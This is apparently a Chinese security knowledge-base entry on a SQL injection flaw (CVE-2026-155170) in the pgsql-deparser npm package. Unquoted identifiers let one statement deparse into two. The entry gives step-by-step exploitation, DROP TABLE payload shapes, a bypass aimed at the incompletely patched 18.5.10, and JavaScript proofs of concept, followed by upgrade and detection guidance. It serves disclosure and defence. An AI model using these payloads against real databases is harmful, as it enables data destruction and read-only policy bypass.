---
id: web-generic-sqli-pgsql-deparser-identifier-injection-simple-query
title: CVE-2026-155170 pgsql-deparser 标识符漏引用注入：AST 里名字不含引号，反解析裸写 `;`/`--`/`)` 让一条 simple query 变成两条语句
type: scenario
domain: web
path: web/generic/sqli
technique: pgsql-deparser-identifier-unquoted-simple-query-multi-statement
tags:
- sqli
- postgresql
- nodejs
- deparser
- identifier-quoting
- simple-query
- stacked-queries
- ast
- sql-gateway
cve:
- CVE-2026-155170
affected_versions: '公告范围 pgsql-deparser 13.19.0–<13.20.1、14.0.0–<14.2.1、15.0.0–<15.2.1、16.0.0–<16.2.2、17.1.0–<17.19.1、18.0.0–<18.5.10；原文实测 18.5.10 经 PR #414 四类位置仍可注入，完整修复 18.5.11（PR #413 f5fe525 随 18.5.10，PR #414 973232b 随 18.5.11）；plpgsql-deparser <18.3.16 同批修复'
severity: high
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
verification:
  verified_by: verifier-V1547
  verified_at: '2026-12-25T18:58:37+08:00'
  notes: '已对照原文（含 CVE 页面图01、trigger_min 图03、source_analysis 图07、debug_trace_full 图09、scope_audit 图10、patch_audit 图11）核对：quoteIdentifier 漏调用位置（5 公告 handler + PR #414 四类）、三种 payload 形状、44 条/7 条 fixture 与 588 组性质测试数据、18.5.10→18.5.11 修复边界、plpgsql-deparser 18.3.15→18.3.16 均与原文一致；affected_versions 与原文公告区间（13.19.0–<13.20.1、14.0.0–<14.2.1、15.0.0–<15.2.1、16.0.0–<16.2.2、17.1.0–<17.19.1、18.0.0–<18.5.10）及 PR #413/#414 修复写法逐字一致。未在本机复跑。'
url: /docs/web/generic/sqli/web-generic-sqli-pgsql-deparser-identifier-injection-simple-query/
draft: false
kb_aliases:
- CVE-2026-155170
- pgsql-deparser 标识符注入
- deparser 标识符未引用
- QuoteUtils.quoteIdentifier 缺失
- libpg-query 反解析注入
- PostgreSQL AST 反解析 SQL 注入
- simple query 多语句注入
- JOIN USING alias 注入
- LISTEN 标识符注入
---

## 一句话结论

`pgsql-deparser`（把 PostgreSQL 解析器 AST 还原成 SQL 文本的 npm 包）在若干 AST 标识符字段上漏调 `QuoteUtils.quoteIdentifier`：PostgreSQL 解析后 AST 的标识符字段只保存去引号后的名字（不记录原 SQL 是否有双引号），靠 deparse 输出端按 `ruleutils.c` 规则重新判断是否需要加双引号。`ListenStmt.conditionname`、`NotifyStmt`/`PrepareStmt`/`ExecuteStmt.name`、`CommonTableExpr.ctename`，以及 JOIN/range 别名、`DefElem.defname`（RANGE/type options）、`FunctionParameter`（ordered-set aggregate 参数类型）等位置直接 `output.push(字段)`，把含 `;`、`--`、`)`、`""`、换行等字符的名字裸写回文本；下游把 deparse 结果交给 `client.query(sqlString)`（node-postgres simple query）时，PostgreSQL 按分号拆分并依次执行多条语句——一条输入 SQL 变成两条。CVE-2026-155170，CWE-89，CVSS 3.1 8.8。

## 原理

- **AST 不带引号**：`parseSync('LISTEN "a; DROP TABLE t"')` 得到 `ListenStmt.conditionname = "a; DROP TABLE t"`；`parseSync('SELECT ... JOIN t2 USING (id) AS "a; DROP TABLE canary"')` 得到 `JoinExpr.join_using_alias.aliasname = "a; DROP TABLE canary"`。同一个合法标识符 `t1` 与 `"t1"` 得到相同 AST 值，解析阶段无法"保留引号"；安全性完全取决于**输出端**是否按位置用对 `QuoteUtils` 规则。
- **deparser 的引用规则**：`QuoteUtils.quoteIdentifier` 移植 PostgreSQL `ruleutils.c`——纯小写、非保留字的名字可不引用，其余用双引号包住并把内部 `"` 写成 `""`；另有按位置的 helper：`quoteIdentifierBeforeType`（对 `without`/`nulls`/`format` 这类在类型名之前的普通关键字强制引用）、`quoteIdentifierAfterDot`（点号后只需词法判断）、`quoteIdentifierAlways`（无条件加引号）。每个 handler/visitor 自己拼接 SQL 片段。
- **漏引用的代码**：18.5.9 的 `deparser.ts` 中 5 个公告 handler 把字段直接推进 `output`：
  - `CommonTableExpr`（3490/3494 行）`output.push(node.ctename)`
  - `PrepareStmt`（6897/6901）`output.push(node.name)`
  - `ExecuteStmt`（6920/6924）`output.push(node.name)`
  - `NotifyStmt`（6949/6953）`output.push(node.conditionname)`
  - `ListenStmt`（6964/6968）`output.push(node.conditionname)`
  - 以及 18.5.10→18.5.11 的一行差异：`JoinExpr` 第 4173 行 `let aliasStr = node.join_using_alias.aliasname;` → 18.5.11 第 4174 行 `QuoteUtils.quoteIdentifier(node.join_using_alias.aliasname)`。
- **公告之外的漏点**：PR #413 的 44 条 `quoted-identifiers.sql` fixture 在 18.5.9 上 `multi=9 / reparse_error=34 / single=1`；9 个变成多语句的位置里 5 个不在公告描述中：`UNLISTEN`、`DEALLOCATE`、`CREATE FOREIGN DATA WRAPPER`、`CREATE OPERATOR FAMILY`、`ALTER ROLE ... RESET`；其余 34 条重解析失败覆盖 `WindowDef`、`NamedArgExpr`、`CallStmt`、`ON CONFLICT ON CONSTRAINT`、FDW options、EventTrigger、OpClass、`ALTER ROLE ... SET`、`EXPLAIN`、`COPY`、`CREATE VIEW`、`CREATE COLLATION` 等（PR #413 一并修）。
- **公告后仍漏的四类（18.5.10 仍可利用，18.5.11/PR #414 修复）**：`JOIN ... USING (...) AS "alias"` 的 `join_using_alias.aliasname`；range 函数别名（`FROM json_to_record('{}') AS "..."`）；`CREATE TYPE ... AS RANGE` / `ALTER TYPE ... SET` 的 `DefElem.defname` 选项名；`CREATE AGGREGATE ... ORDER BY` 的 `FunctionParameter` 参数类型。PR #414 同时加入 `deparser-identifier-quoting.cjs` ESLint 静态规则（64 个 `identifierFields`，11 处带理由的 `deparser-quoting-allow` 例外）。
- **为什么变成多语句**：`node-postgres` 的 `client.query(sqlString)` 走 simple query 协议，PostgreSQL 按分号拆成多条语句依次执行；驱动把结果拼成数组返回（`command`/`rowCount`/`rows`）。simple query 多条语句在隐式事务中执行，**第一条必须语法合法且执行账号有权限**，否则后续不生效。常规参数化查询的绑定值不进入 AST 标识符字段（`WHERE id = $1` 不受影响）；只有"deparse 文本直接当字符串查询执行"的用法受影响。
- **实测数据（三版对照，libpg-query 18.3.0 / PostgreSQL 18.3 / Node.js v24.21.0）**：
  - 44 条 PR #413 fixture：18.5.9 `multi=9 / reparse_error=34 / single=1`；18.5.10 与 18.5.11 全部 `multi=0 / reparse_error=0 / single=44`。
  - 7 条 PR #414 fixture：18.5.9 与 18.5.10 均 `multi=0 / reparse_error=3 / single=4`；18.5.11 `single=7`。
  - 5 个注入用例：18.5.10 中 4 个变 2 条语句（JOIN alias、range alias、type option、alter type）、1 个 `reparse_err`（agg order）；18.5.11 全部 1 条。
  - 49 类语句模板 × 12 种标识符 = 588 组性质测试：18.5.9 `reparseErr=305 / multi=9 / astDiff=78`；18.5.10 `reparseErr=38 / multi=2 / astDiff=15`；18.5.11 三项归零。
  - 最小触发：`LISTEN "a; DROP TABLE t"` → 18.5.9 输出 `LISTEN a; DROP TABLE t`（重解析 2 条：ListenStmt + DropStmt `objects=["t"]`）；18.5.10/18.5.11 输出 `LISTEN "a; DROP TABLE t"`（1 条）。

## 触发条件

- 业务接收完整 SQL 文本（或可控标识符拼入 SQL 后经 parse/deparse），标识符位置用户可控：别名、表名、列名、CTE 名、游标名、FDW option 名、RANGE subtype 名等。
- 执行层使用 `deparseSync` 的结果继续执行，且走无绑定参数的 simple query（`client.query(sqlString)`）或按分号拆句的字符串查询。参数化查询/扩展协议不受该路径影响。
- 数据库执行账号对第二条语句有权限（只读账号下第二条 `DROP` 会失败，但第一条已执行、语句数已突破；换成 `pg_sleep`、数据读取或可执行函数时后果取决于账号权限）。
- 目标为 `pgsql-deparser` 受影响版本：公告 13.19.0–<13.20.1、14.0.0–<14.2.1、15.0.0–<15.2.1、16.0.0–<16.2.2、17.1.0–<17.19.1、18.0.0–<18.5.10；18.5.10 仍可经 PR #414 四类位置利用，完整修复为 18.5.11。

## 利用步骤

1. 确认使用 `libpg-query`/`pgsql-parser` 解析、`pgsql-deparser` 反解析，且反解析结果被直接 `client.query(sql)` 执行；对照版本可看 `pgsql-parser` 传递依赖的 `pgsql-deparser` 版本（`pgsql-parser@18.4.10` 带 `pgsql-deparser@18.5.10`；`plpgsql-deparser@18.3.15` 的嵌套 `node_modules` 里还有 `18.5.9`）。
2. 选一个可注入的标识符位置，按「名字所在的语法位置」选载荷形状：
   - **名字位于语句末尾**：`LISTEN "a; DROP TABLE t"`、`UNLISTEN "a; DROP TABLE t"`、`DEALLOCATE "a; DROP TABLE t"`、`CREATE FOREIGN DATA WRAPPER "a; DROP TABLE t"` → 反解析成 `LISTEN a; DROP TABLE t` 等两条语句。
   - **名字后面还有语法尾巴**：用 `--` 注释掉剩余部分，如 `PREPARE "p AS SELECT 1; DROP TABLE t; --" AS SELECT 1` → `PREPARE p AS SELECT 1; DROP TABLE t; -- AS SELECT 1`（`-- AS SELECT 1` 被注释）。
   - **名字位于括号包裹的选项列表**：名字里先用 `)` 关闭外层括号，再用 `--` 注释剩余语法，如 `CREATE TYPE my_range AS RANGE ("subtype = int4); DROP TABLE canary; --" = int4)` → `CREATE TYPE my_range AS RANGE (subtype = int4); DROP TABLE canary; -- = int4)`（两条都合法）；`ALTER TYPE my_type SET ("textrecv); DROP TABLE t; --" = textrecv)` 同理。
3. 第一条语句选语法合法且有权限的：`any` 模式下 `LISTEN`/`UNLISTEN`/`PREPARE` 不需要表对象；只读模式下用 `SELECT * FROM t1 JOIN t2 USING (id) AS "a; DROP TABLE canary"`（顶层仍是 SelectStmt，`t1`/`t2` 有 `id` 列即可）。
4. 通过业务接口提交该 SQL；`parseSync(sql)` 输入仍是 1 条语句，deparse 输出变成 2 条，`client.query(deparsedSql)` 执行 `SELECT -> DROP`（或 `LISTEN -> DROP`、`CREATE -> DROP`），可删表（`canary`）或做第二条语句允许的任何操作。
5. 对照/复核：把 deparse 输出再 `parseSync` 看 `stmts.length` 是否为 2；`second stmt` 的 `DropStmt.objects` 给出第二条语句目标（18.5.9 的 LISTEN 为 `["t"]`，18.5.10 的 JOIN 为 `["canary"]`）。
6. 版本绕过：若目标已是 18.5.10（公告称修复），改打 PR #414 四类位置：`JOIN ... AS "a; DROP TABLE t"`、`FROM json_to_record('{}') AS "a; DROP TABLE t; --" (id int)`、`CREATE TYPE ... AS RANGE ("subtype = int4); DROP TABLE t; --" = int4)`、`ALTER TYPE ... SET ("textrecv); DROP TABLE t; --" = textrecv)`、`CREATE AGGREGATE ... (ORDER BY "int; DROP TABLE t; --")`（agg order 在 18.5.10 上为 reparse_err，前四类直接 2 条语句）。

## PoC

```javascript
// trigger_min.js 核心（libpg-query + 三版 deparser）
const { loadModule, parseSync } = require('libpg-query');
// V = {'18.5.9': require('dep-1859'), '18.5.10': require('dep-18510'), '18.5.11': require('dep-18511')}
await loadModule();
const sql = 'LISTEN "a; DROP TABLE t"';
const ast = parseSync(sql);
for (const [v, m] of Object.entries(V)) {
  const out = m.deparseSync(ast);
  console.log(v, 'reparse_stmts=' + parseSync(out).stmts.length, out);
}
// 18.5.9  reparse_stmts=2  LISTEN a; DROP TABLE t
// 18.5.10 reparse_stmts=1  LISTEN "a; DROP TABLE t"
// 18.5.11 reparse_stmts=1  LISTEN "a; DROP TABLE t"
```

```javascript
// simple query 执行（只读模式下仍可用的 JOIN 别名载荷，18.5.9/18.5.10）
const sql = 'SELECT * FROM t1 JOIN t2 USING (id) AS "a; DROP TABLE canary"';
const ast = parseSync(sql);                       // 1 条 SelectStmt
const deparsed = require('dep-18510').deparseSync(ast);
const client = new Client(dbConfig); await client.connect();
const result = await client.query(deparsed);      // 无参数 simple query
// result 数组：[{command:'SELECT', rowCount:1, rows:[{id:1}]}, {command:'DROP', rowCount:null}]
```

对照矩阵（13 组，`canary` 表是否仍存在）：18.5.9 `any` 下 LISTEN/UNLISTEN/PREPARE 均 `DEP=2`、执行 `LISTEN/UNLISTEN/PREPARE -> DROP`、`CANARY=false`；18.5.10 `any` RANGE `DEP=2`、`CREATE -> DROP`、`CANARY=false`；18.5.10 `readonly` JOIN `DEP=2`、`SELECT -> DROP`、`CANARY=false`；18.5.11 LISTEN/JOIN 均 `DEP=1`、RANGE 重解析 1 条后 PostgreSQL 报 `type attribute ... not recognized`（无第二条命令）、`CANARY=true`。本机未复跑（引用原文实验数据）。

## 变体与关联

- [[web-generic-sqli-readonly-gateway-ast-whitelist-deparse-reparse-bypass]]：本漏洞在"只读 SQL 网关"上的利用场景——输入 AST 白名单只看到 1 条 SelectStmt，执行的是 deparse 文本，`JOIN ... AS "a; DROP TABLE canary"` 在 18.5.10 上仍打穿只读策略（`SELECT -> DROP`），并给 `+guard` 重解析拦法。
- [[defense-hardening-sql-gateway-ast-whitelist-deparse-output-reparse-guard]]：修复与加固（升 18.5.11/18.3.16、输出再解析 guard、绑定参数、只读账号、嵌套依赖扫描、命令序列告警）。
- 变体：同批 `plpgsql-deparser` 18.3.15 在 `DECLARE` 段把变量名裸写（输入 `CREATE FUNCTION ... DECLARE "a; DROP TABLE t" int := 1; ...` → 输出 `DECLARE a; DROP TABLE t int := 1;`），18.3.16 修复；PL/pgSQL 函数体在 `AS $$...$$` 字符串里，不是顶层第二条语句，风险在于依赖方重建 `CREATE FUNCTION` 时标识符范围被改写（17 个失败用例覆盖块标签、循环标签、游标、变量声明、`GET DIAGNOSTICS`、异常条件、`%TYPE`/`%ROWTYPE`）。
- 变体：`DefElem.defname` 在不同父节点下可能是关键字（`HANDLER`、`VALIDATOR`、`LOGIN`）或标识符（FDW OPTIONS、RANGE subtype、`ALTER TYPE ... SET` 选项名）——18.5.11 因此保留 11 处 `deparser-quoting-allow` 例外让语法关键字按关键字输出。
- 边界：纯小写普通名字（`t1`、`id`）即使漏调用也看起来正常，源码审计/测试需要特殊标识符（`a; DROP TABLE t`、`a"b`、`Upper Case`、`without/nulls/format`、`select`、`a.b`、`a--b`、`a/*b*/`、`a space`、`a\nb`）；参数化查询（绑定值不进 AST 标识符字段）不走本路径；`quoteIdentifier` 只能救"名字需要引用"的字段，前缀 `[`/`L...;` 等数组名不在该函数职责内。

## 检测与防御

- **升级**：`pgsql-deparser >= 18.5.11`（不要停在公告所称的 18.5.10）、`plpgsql-deparser >= 18.3.16`；`pgsql-parser@18.4.11` 或 `overrides` 固定 `pgsql-deparser@18.5.11`；排查 `package-lock.json` 所有嵌套 `node_modules/.../pgsql-deparser` 版本（`pgsql-parser@18.4.10` 带 18.5.10、`plpgsql-deparser@18.3.15` 带 18.5.9）。
- **网关/执行层**：对 `deparseSync(ast)` 输出再次 `parseSync` 并要求 `stmts.length === 1`（`+guard`；更严格比较去掉 `location`/`*_location`/`*_len` 的归一化 AST）；用扩展查询协议绑定参数（`client.query(sql, values)` / `QueryConfig`）代替 simple query 字符串；标识符走白名单映射或安全引用工具（`pg-format` 一类）。
- **权限**：网关/只读接口使用独立只读数据库账号，不复用 owner；关闭 `CREATE`、`TRUNCATE` 等不必要权限；第二条若为 `SELECT pg_sleep(...)` 或数据读取仍可能生效，权限判定要按账号实际能力。
- **检测**：日志同时记录输入 SQL、反解析 SQL、输入/输出语句数与顶层节点类型、重解析错误、数据库命令序列；对"输入 1 条、输出非 1 条"和命令序列出现 `->`（`LISTEN -> DROP`、`UNLISTEN -> DROP`、`PREPARE -> DROP`、`SELECT -> DROP`、`CREATE -> DROP`）告警；双引号标识符内含 `;`、`--`、`/*`、`)`、换行等字符的请求可疑；`ListenStmt`/`UnlistenStmt`/`PrepareStmt`/`ExecuteStmt`/`JoinExpr AS`/`CREATE TYPE ... RANGE` 等位置出现分号双引号标识符时重点回查。
- **响应**：确认被删对象（`pg_class`、`pg_type`）与审计日志中的 `DROP`/`CREATE TYPE` 变更；保留 `deparser_version` 与 `policy_mode` 便于确认请求经过哪个版本。
